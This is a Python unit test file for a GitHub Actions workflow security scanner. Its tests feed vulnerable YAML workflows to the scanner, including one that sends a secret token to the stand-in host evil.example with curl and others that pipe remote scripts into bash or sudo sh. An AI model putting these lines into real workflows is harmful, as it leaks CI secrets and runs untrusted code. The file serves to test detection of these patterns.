"""Comprehensive unit tests for GitHubActions Mini (Product 37 — Free Lead Magnet)."""

from __future__ import annotations

import io
import json
import os
import tempfile
import unittest
from contextlib import redirect_stdout

import ghaguard_mini as mini

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
PINNED_CHECKOUT = "actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683"


def _ids(findings):
    return {f.rule_id for f in findings}


class TestGitHubActionsMini(unittest.TestCase):
    def test_01_rule_catalog_has_8_unique_rules(self):
        self.assertEqual(len(mini.RULE_CATALOG), 8)
        ids = [r["id"] for r in mini.RULE_CATALOG]
        self.assertEqual(ids, [f"GHAM00{i}" for i in range(1, 9)])

    def test_02_gham001_unpinned_tag_triggers(self):
        yml = "on: push\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: actions/checkout@v4\n"
        self.assertIn("GHAM001", _ids(mini.scan_workflow_text(yml)))

    def test_03_gham001_unpinned_branch_main_triggers(self):
        yml = "on: push\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: thirdparty/tool@main\n"
        self.assertIn("GHAM001", _ids(mini.scan_workflow_text(yml)))

    def test_04_gham001_pinned_40hex_sha_passes(self):
        yml = f"on: push\npermissions: {{ contents: read }}\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: {PINNED_CHECKOUT}\n"
        self.assertNotIn("GHAM001", _ids(mini.scan_workflow_text(yml)))

    def test_05_gham001_local_action_passes(self):
        yml = "on: push\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: ./local-action\n"
        self.assertNotIn("GHAM001", _ids(mini.scan_workflow_text(yml)))

    def test_06_gham002_pull_request_target_head_sha_triggers(self):
        yml = f"on: pull_request_target\npermissions: {{ contents: read }}\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: {PINNED_CHECKOUT}\n        with:\n          ref: ${{{{ github.event.pull_request.head.sha }}}}\n"
        self.assertIn("GHAM002", _ids(mini.scan_workflow_text(yml)))

    def test_07_gham002_pull_request_target_head_ref_triggers(self):
        yml = f"on:\n  pull_request_target:\npermissions: {{ contents: read }}\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: {PINNED_CHECKOUT}\n        with:\n          ref: ${{{{ github.head_ref }}}}\n"
        self.assertIn("GHAM002", _ids(mini.scan_workflow_text(yml)))

    def test_08_gham002_normal_pull_request_checkout_passes(self):
        yml = f"on: pull_request\npermissions: {{ contents: read }}\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: {PINNED_CHECKOUT}\n        with:\n          ref: ${{{{ github.event.pull_request.head.sha }}}}\n"
        self.assertNotIn("GHAM002", _ids(mini.scan_workflow_text(yml)))

    def test_09_gham003_script_injection_pr_title(self):
        yml = "on: pull_request\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo ${{ github.event.pull_request.title }}\n"
        self.assertIn("GHAM003", _ids(mini.scan_workflow_text(yml)))

    def test_10_gham003_script_injection_issue_comment_multiline(self):
        yml = "on: issue_comment\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: |\n          echo \"Comment: ${{ github.event.comment.body }}\"\n"
        self.assertIn("GHAM003", _ids(mini.scan_workflow_text(yml)))

    def test_11_gham003_script_injection_head_ref(self):
        yml = "on: pull_request\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: git branch ${{ github.head_ref }}\n"
        self.assertIn("GHAM003", _ids(mini.scan_workflow_text(yml)))

    def test_12_gham003_safe_env_var_passes(self):
        yml = "on: pull_request\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - env:\n          TITLE: ${{ github.event.pull_request.title }}\n        run: echo \"$TITLE\"\n"
        self.assertNotIn("GHAM003", _ids(mini.scan_workflow_text(yml)))

    def test_13_gham004_permissions_write_all_triggers(self):
        yml = "on: push\npermissions: write-all\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps: []\n"
        self.assertIn("GHAM004", _ids(mini.scan_workflow_text(yml)))

    def test_14_gham004_job_level_write_all_triggers(self):
        yml = "on: push\npermissions: { contents: read }\njobs:\n  b:\n    permissions: write-all\n    runs-on: ubuntu-24.04\n    steps: []\n"
        self.assertIn("GHAM004", _ids(mini.scan_workflow_text(yml)))

    def test_15_gham005_missing_permissions_triggers(self):
        yml = "on: push\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps: []\n"
        self.assertIn("GHAM005", _ids(mini.scan_workflow_text(yml)))

    def test_16_gham005_explicit_permissions_passes(self):
        yml = "on: push\npermissions:\n  contents: read\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps: []\n"
        self.assertNotIn("GHAM005", _ids(mini.scan_workflow_text(yml)))

    def test_17_gham006_self_hosted_on_pull_request_triggers(self):
        yml = "on: pull_request\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: self-hosted\n    steps: []\n"
        self.assertIn("GHAM006", _ids(mini.scan_workflow_text(yml)))

    def test_18_gham006_self_hosted_array_on_issue_comment_triggers(self):
        yml = "on: [push, issue_comment]\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: [self-hosted, linux]\n    steps: []\n"
        self.assertIn("GHAM006", _ids(mini.scan_workflow_text(yml)))

    def test_19_gham006_self_hosted_on_push_only_passes(self):
        yml = "on: push\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: self-hosted\n    steps: []\n"
        self.assertNotIn("GHAM006", _ids(mini.scan_workflow_text(yml)))

    def test_20_gham007_echo_secret_triggers(self):
        yml = "on: push\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo ${{ secrets.API_KEY }}\n"
        self.assertIn("GHAM007", _ids(mini.scan_workflow_text(yml)))

    def test_21_gham007_tojson_secrets_triggers(self):
        yml = "on: push\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo '${{ toJSON(secrets) }}'\n"
        self.assertIn("GHAM007", _ids(mini.scan_workflow_text(yml)))

    def test_22_gham007_curl_secret_exfil_triggers(self):
        yml = "on: push\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: curl -d ${{ secrets.TOKEN }} https://evil.example\n"
        self.assertIn("GHAM007", _ids(mini.scan_workflow_text(yml)))

    def test_23_gham008_curl_pipe_bash_triggers(self):
        yml = "on: push\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: curl -sSL https://example.com/i.sh | bash\n"
        self.assertIn("GHAM008", _ids(mini.scan_workflow_text(yml)))

    def test_24_gham008_wget_pipe_sudo_sh_triggers(self):
        yml = "on: push\npermissions: { contents: read }\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: wget -qO- https://example.com/i.sh | sudo sh\n"
        self.assertIn("GHAM008", _ids(mini.scan_workflow_text(yml)))

    def test_25_sample_vulnerable_workflow_triggers_7_rules(self):
        fp = os.path.join(BASE_DIR, "sample_vulnerable_workflow.yml")
        with open(fp, "r", encoding="utf-8") as fh:
            findings = mini.scan_workflow_text(fh.read(), fp)
        ids = _ids(findings)
        for rid in ("GHAM001", "GHAM002", "GHAM003", "GHAM004", "GHAM006", "GHAM007", "GHAM008"):
            self.assertIn(rid, ids)

    def test_26_sample_hardened_workflow_has_zero_findings(self):
        fp = os.path.join(BASE_DIR, "sample_hardened_workflow.yml")
        with open(fp, "r", encoding="utf-8") as fh:
            findings = mini.scan_workflow_text(fh.read(), fp)
        self.assertEqual(findings, [])
        self.assertEqual(mini.compute_score(findings), (100, "A"))

    def test_27_cli_demo_mode_strict_exits_1(self):
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = mini.main(["--demo", "--strict"])
        self.assertEqual(rc, 1)
        out = buf.getvalue()
        self.assertIn("GitHubActions Mini", out)
        self.assertIn("LS-65", out)
        self.assertIn("LS-57", out)

    def test_28_cli_demo_json_output_valid(self):
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = mini.main(["--demo", "--format", "json"])
        self.assertEqual(rc, 0)
        data = json.loads(buf.getvalue())
        self.assertEqual(data["sku"], "Product37")
        self.assertEqual(data["rules_evaluated"], 8)
        self.assertGreaterEqual(len(data["findings"]), 7)

    def test_29_cli_hardened_file_strict_exits_0(self):
        fp = os.path.join(BASE_DIR, "sample_hardened_workflow.yml")
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = mini.main([fp, "--strict"])
        self.assertEqual(rc, 0)
        self.assertIn("PASS:", buf.getvalue())

    def test_30_cli_list_rules(self):
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = mini.main(["--list-rules"])
        self.assertEqual(rc, 0)
        self.assertIn("GHAM001", buf.getvalue())
        self.assertIn("GHAM008", buf.getvalue())

    def test_31_cli_directory_scan_finds_multiple_yml(self):
        with tempfile.TemporaryDirectory() as td:
            for name, body in [
                ("a.yml", "on: push\npermissions: { contents: read }\njobs: {}\n"),
                ("b.yaml", "on: push\npermissions: write-all\njobs: {}\n"),
            ]:
                with open(os.path.join(td, name), "w", encoding="utf-8") as fh:
                    fh.write(body)
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = mini.main([td, "--format", "json"])
            self.assertEqual(rc, 0)
            data = json.loads(buf.getvalue())
            self.assertEqual(data["workflows_audited"], 2)
            self.assertEqual(len(data["findings"]), 1)

    def test_32_score_grade_boundaries(self):
        def mk(sev):
            return mini.MiniFinding("GHAM001", sev, "CWE-1", "t", "f", 1, "m", "fix")
        self.assertEqual(mini.compute_score([]), (100, "A"))
        self.assertEqual(mini.compute_score([mk("HIGH")]), (88, "B"))
        self.assertEqual(mini.compute_score([mk("CRITICAL")]), (75, "C"))
        self.assertEqual(mini.compute_score([mk("CRITICAL"), mk("HIGH")]), (63, "D"))
        self.assertEqual(mini.compute_score([mk("CRITICAL"), mk("CRITICAL")]), (50, "F"))

    def test_33_comments_in_yaml_do_not_trigger_false_positives(self):
        yml = "on: push\npermissions: { contents: read }\n# permissions: write-all\n# curl https://x | bash\njobs: {}\n"
        self.assertEqual(mini.scan_workflow_text(yml), [])

    def test_34_finding_to_dict_keys(self):
        f = mini.scan_workflow_text(mini.DEMO_WORKFLOW)[0]
        d = f.to_dict()
        for k in ("rule_id", "severity", "cwe", "title", "source_file", "line_number", "message", "remediation"):
            self.assertIn(k, d)

    def test_35_text_output_includes_upgrade_cta(self):
        out = mini.render_text([], 1)
        self.assertIn("https://laabe-studio.pages.dev/", out)
        self.assertIn("LS-65", out)
        self.assertIn("LS-57", out)


if __name__ == "__main__":
    unittest.main()
